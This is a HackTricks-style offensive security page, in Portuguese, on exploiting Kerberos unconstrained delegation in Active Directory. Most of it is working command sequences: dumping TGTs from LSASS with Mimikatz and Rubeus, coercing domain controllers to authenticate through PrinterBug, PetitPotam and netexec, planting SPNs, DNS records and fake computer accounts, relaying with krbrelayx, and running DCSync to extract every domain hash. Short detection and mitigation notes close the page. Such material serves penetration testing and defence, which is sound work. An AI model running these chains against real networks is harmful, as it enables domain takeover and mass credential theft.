# <span class="translation-source-anchor" id="unconstrained-delegation"></span>Delegação irrestrita

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="unconstrained-delegation-1"></span>Delegação irrestrita

Este é um recurso que um administrador de domínio pode configurar para qualquer **computador** dentro do domínio. Então, sempre que um **usuário fizer login** no computador, uma **cópia do TGT** desse usuário será **enviada dentro do TGS** fornecido pelo DC **e salva na memória do LSASS**. Assim, se você tiver privilégios de administrador na máquina, poderá **extrair os tickets e se passar pelos usuários** em qualquer máquina.

Portanto, se um administrador de domínio fizer login em um computador com o recurso "Delegação irrestrita" ativado e você tiver privilégios de administrador local nessa máquina, poderá extrair o ticket e se passar pelo administrador de domínio em qualquer lugar (escalonamento de privilégios no domínio).

Você pode **encontrar objetos de computador com esse atributo** verificando se o atributo [userAccountControl](<https://msdn.microsoft.com/en-us/library/ms680832(v=vs.85).aspx>) contém [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>). Você pode fazer isso com um filtro LDAP como ‘(userAccountControl:1.2.840.113556.1.4.803:=524288)’, que é o que o powerview faz:

```bash
# List unconstrained computers
## Powerview
## A DCs always appear and might be useful to attack a DC from another compromised DC from a different domain (coercing the other DC to authenticate to it)
Get-DomainComputer –Unconstrained –Properties name
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)'

## ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" --attributes samaccountname,dnshostname,operatingsystem

# Export tickets with Mimikatz
## Access LSASS memory
privilege::debug
sekurlsa::tickets /export #Recommended way
kerberos::list /export #Another way

# Monitor logins and export new tickets
## Doens't access LSASS memory directly, but uses Windows APIs
Rubeus.exe dump
Rubeus.exe monitor /interval:10 [/filteruser:<username>] #Check every 10s for new TGTs
```

Carregue na memória o ticket do Administrador (ou do usuário vítima) com **Mimikatz** ou **Rubeus para realizar** um [**Pass the Ticket**](pass-the-ticket.md).\
Mais informações: [https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)<sup>[[2]](#references)</sup>\
[**Mais informações sobre delegação irrestrita no ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="force-authentication"></span>**Forçar autenticação**

Se um invasor conseguir **comprometer um computador autorizado para "Delegação irrestrita"**, ele poderá **enganar** um **servidor de impressão** para que faça **login automaticamente** nele, **salvando um TGT** na memória do servidor.\
Em seguida, o invasor poderá realizar um **ataque Pass the Ticket para se passar pela** conta de computador do servidor de impressão.

Para fazer um servidor de impressão se autenticar em qualquer máquina, você pode usar o [**SpoolSample**](https://github.com/leechristensen/SpoolSample):

```bash
.\SpoolSample.exe <printmachine> <unconstrinedmachine>
```

Se o TGT for de um controlador de domínio, você poderá realizar um [**ataque DCSync**](acl-persistence-abuse/index.html#dcsync) e obter todos os hashes do DC.\
[**Mais informações sobre esse ataque no ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)<sup>[[10]](#references)</sup>

Veja aqui outras maneiras de **forçar uma autenticação:**


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

Qualquer outro método de coerção que faça a vítima se autenticar com **Kerberos** no seu host com delegação irrestrita também funciona. Em ambientes modernos, isso geralmente significa substituir o fluxo clássico do PrinterBug por **PetitPotam**, **DFSCoerce**, **ShadowCoerce**, **MS-EVEN** ou coerção baseada em **WebClient/WebDAV**, dependendo de qual interface RPC está acessível.

### <span class="translation-source-anchor" id="abusing-a-userservice-account-with-unconstrained-delegation"></span>Abuso de uma conta de usuário/serviço com delegação irrestrita

A delegação irrestrita **não se limita a objetos de computador**. Uma **conta de usuário/serviço** também pode ser configurada com `TRUSTED_FOR_DELEGATION`. Nesse cenário, o requisito prático é que a conta receba tickets de serviço Kerberos para um **SPN que lhe pertença**.

Isso leva a 2 caminhos de ataque muito comuns:

1. Você compromete a senha/hash da **conta de usuário** com delegação irrestrita e, em seguida, **adiciona um SPN** a essa mesma conta.
2. A conta já tem um ou mais SPNs, mas um deles aponta para um **nome de host obsoleto/desativado**; recriar o **registro DNS A** ausente é suficiente para sequestrar o fluxo de autenticação sem modificar o conjunto de SPNs.<sup>[[8]](#references)</sup>

Fluxo mínimo no Linux:

```bash
# 1) Find unconstrained-delegation users and their SPNs
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)' -Properties serviceprincipalname | ? {$_.serviceprincipalname}
findDelegation.py -target-domain <DOMAIN_FQDN> <DOMAIN>/<USER>:'<PASS>'

# 2) If needed, add a listener SPN to the compromised unconstrained user
python3 addspn.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -s 'HOST/kud-listener.<DOMAIN_FQDN>' --target-type samname <DC_IP>

# 3) Make the hostname resolve to your attacker box
python3 dnstool.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -r 'kud-listener.<DOMAIN_FQDN>' -a add -t A -d <ATTACKER_IP> <DC_IP>

# 4) Start krbrelayx with the unconstrained user's Kerberos material
#    For user accounts, the salt is usually UPPERCASE_REALM + samAccountName
python3 krbrelayx.py --krbsalt '<DOMAIN_FQDN_UPPERCASE>svc_kud' --krbpass '<PASS>' -dc-ip <DC_IP>

# 5) Coerce the DC/target server to authenticate to the SPN you own
python3 printerbug.py '<DOMAIN>/svc_kud:<PASS>'@<DC_FQDN> kud-listener.<DOMAIN_FQDN>
# Or swap the coercion primitive for PetitPotam / DFSCoerce / Coercer if needed

# 6) Reuse the captured ccache for DCSync or lateral movement
KRB5CCNAME=DC1\\$@<DOMAIN_FQDN>_krbtgt@<DOMAIN_FQDN>.ccache \
  secretsdump.py -k -no-pass -just-dc <DOMAIN_FQDN>/ -dc-ip <DC_IP>
```

Notes:

- Isso é especialmente útil quando o principal com delegação irrestrita é uma **conta de serviço** e você tem apenas as credenciais dela, sem execução de código em um host associado ao domínio.
- Se o usuário-alvo já tiver um **SPN obsoleto**, recriar o **registro DNS** correspondente pode gerar menos ruído do que gravar um novo SPN no AD.
- Técnicas recentes centradas no Linux usam `addspn.py`, `dnstool.py`, `krbrelayx.py` e uma primitiva de coerção; não é necessário acessar um host Windows para concluir a cadeia.

### <span class="translation-source-anchor" id="abusing-unconstrained-delegation-with-an-attacker-created-computer"></span>Abuso da delegação irrestrita com um computador criado pelo atacante

Os domínios modernos costumam ter `MachineAccountQuota > 0` (padrão 10), permitindo que qualquer principal autenticado crie até N objetos de computador. Se você também tiver o privilégio de token `SeEnableDelegationPrivilege` (ou direitos equivalentes), poderá configurar o computador recém-criado como confiável para delegação irrestrita e capturar TGTs de entrada de sistemas privilegiados.<sup>[[1]](#references)</sup>

Fluxo geral:

1) Crie um computador sob seu controle

```bash
# Impacket addcomputer.py (any authenticated user if MachineAccountQuota > 0)
addcomputer.py -computer-name <FAKEHOST> -computer-pass '<Strong.Passw0rd>' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
```

2) Faça com que o nome de host falso possa ser resolvido no domínio

```bash
# krbrelayx dnstool.py - add an A record for the host FQDN to point to your listener IP
python3 dnstool.py -u '<DOMAIN>\\<FAKEHOST>$' -p '<Strong.Passw0rd>' \
  --action add --record <FAKEHOST>.<DOMAIN_FQDN> --type A --data <ATTACKER_IP> \
  -dns-ip <DC_IP> <DC_FQDN>
```

3) Habilite a delegação irrestrita no computador controlado pelo atacante

```bash
# Requires SeEnableDelegationPrivilege (commonly held by domain admins or delegated admins)
# BloodyAD example
bloodyAD -d <DOMAIN_FQDN> -u <USER> -p '<PASS>' --host <DC_FQDN> add uac '<FAKEHOST>$' -f TRUSTED_FOR_DELEGATION
```

Por que isso funciona: com a delegação irrestrita, a LSA em um computador com delegação habilitada armazena em cache os TGTs de entrada. Se você induzir um DC ou servidor privilegiado a se autenticar no seu host falso, o TGT da máquina será armazenado e poderá ser exportado.

4) Inicie o krbrelayx no modo de exportação e prepare o material Kerberos

```bash
# Older labs often use RC4/NT hashes, but modern domains frequently negotiate AES for machine accounts.
# Prefer supplying the AES key directly, or derive it from the known password+salt if needed.
python3 krbrelayx.py --aesKey <AES256_KEY> -dc-ip <DC_IP>

# Alternative if you know the password and correct Kerberos salt:
python3 krbrelayx.py --krbpass '<Strong.Passw0rd>' --krbsalt '<CASE_SENSITIVE_SALT>' -dc-ip <DC_IP>
```

5) Induza a autenticação do DC/servidores no seu host falso

```bash
# netexec (CME fork) coerce_plus module supports multiple coercion vectors
# Common options: METHOD=PrinterBug|PetitPotam|DFSCoerce|MSEven
netexec smb <DC_FQDN> -u '<FAKEHOST>$' -p '<Strong.Passw0rd>' -M coerce_plus -o LISTENER=<FAKEHOST>.<DOMAIN_FQDN> METHOD=PrinterBug
```

O krbrelayx salvará arquivos ccache quando uma máquina se autenticar, por exemplo:

```
Got ticket for DC1$@DOMAIN.TLD [krbtgt@DOMAIN.TLD]
Saving ticket in DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache
```

6) Use o TGT capturado da máquina do DC para executar o DCSync

```bash
# Create a krb5.conf for the realm (netexec helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# Use the saved ccache to DCSync (netexec helper)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Alternatively with Impacket (Kerberos from ccache)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

Observações e requisitos:

- `MachineAccountQuota > 0` habilita a criação de computadores sem privilégios; caso contrário, você precisa de direitos explícitos.
- Definir `TRUSTED_FOR_DELEGATION` em um computador requer `SeEnableDelegationPrivilege` (ou administrador de domínio).
- Garanta a resolução do nome do seu host falso (registro DNS A) para que o DC possa acessá-lo pelo FQDN.
- A coerção requer um vetor viável (PrinterBug/MS-RPRN, EFSRPC/PetitPotam, DFSCoerce, MS-EVEN etc.). Se possível, desative esses vetores nos DCs.
- Se a conta da vítima estiver marcada como **"A conta é confidencial e não pode ser delegada"** ou for membro de **Usuários Protegidos**, o TGT encaminhado não será incluído no tíquete de serviço, portanto, essa cadeia não produzirá um TGT reutilizável.<sup>[[9]](#references)</sup>
- Se o **Credential Guard** estiver habilitado no cliente/servidor de autenticação, o Windows bloqueará a **delegação Kerberos irrestrita**, o que pode fazer com que caminhos de coerção válidos falhem do ponto de vista do operador.

Ideias de detecção e fortalecimento:

- Gere alertas para o Evento ID 4741 (conta de computador criada) e 4742/4738 (conta de computador/usuário alterada) quando o UAC `TRUSTED_FOR_DELEGATION` estiver definido.
- Monitore a inclusão de registros DNS A incomuns na zona do domínio.
- Fique atento a picos de eventos 4768/4769 provenientes de hosts inesperados e a autenticações de DCs em hosts que não sejam DCs.
- Restrinja `SeEnableDelegationPrivilege` a um conjunto mínimo, defina `MachineAccountQuota=0` quando viável e desabilite o Print Spooler nos DCs. Aplique a assinatura LDAP e a vinculação de canal.

### <span class="translation-source-anchor" id="mitigation"></span>Mitigação

- Limite os logins de DA/Admin a serviços específicos
- Defina "A conta é confidencial e não pode ser delegada" para contas privilegiadas.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [HTB: Delegate — credenciais SYSVOL → Kerberoast direcionado → Delegação irrestrita → DCSync para DA](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [2] [harmj0y – S4U2Pwnage](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)
- [3] [ired.team – Comprometimento de domínio por meio de delegação irrestrita](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)
- [4] [krbrelayx](https://github.com/dirkjanm/krbrelayx)
- [5] [Impacket addcomputer.py](https://github.com/fortra/impacket)
- [6] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [7] [netexec (fork do CME)](https://github.com/Pennyw0rth/NetExec)
- [8] [Praetorian – Delegação irrestrita no Active Directory](https://www.praetorian.com/blog/unconstrained-delegation-active-directory/)
- [9] [Microsoft Learn – Grupo de segurança Usuários Protegidos](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- [10] [ired.team – Comprometimento de domínio por meio de servidor de impressão do DC e delegação Kerberos](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)

{{#include ../../banners/hacktricks-training.md}}
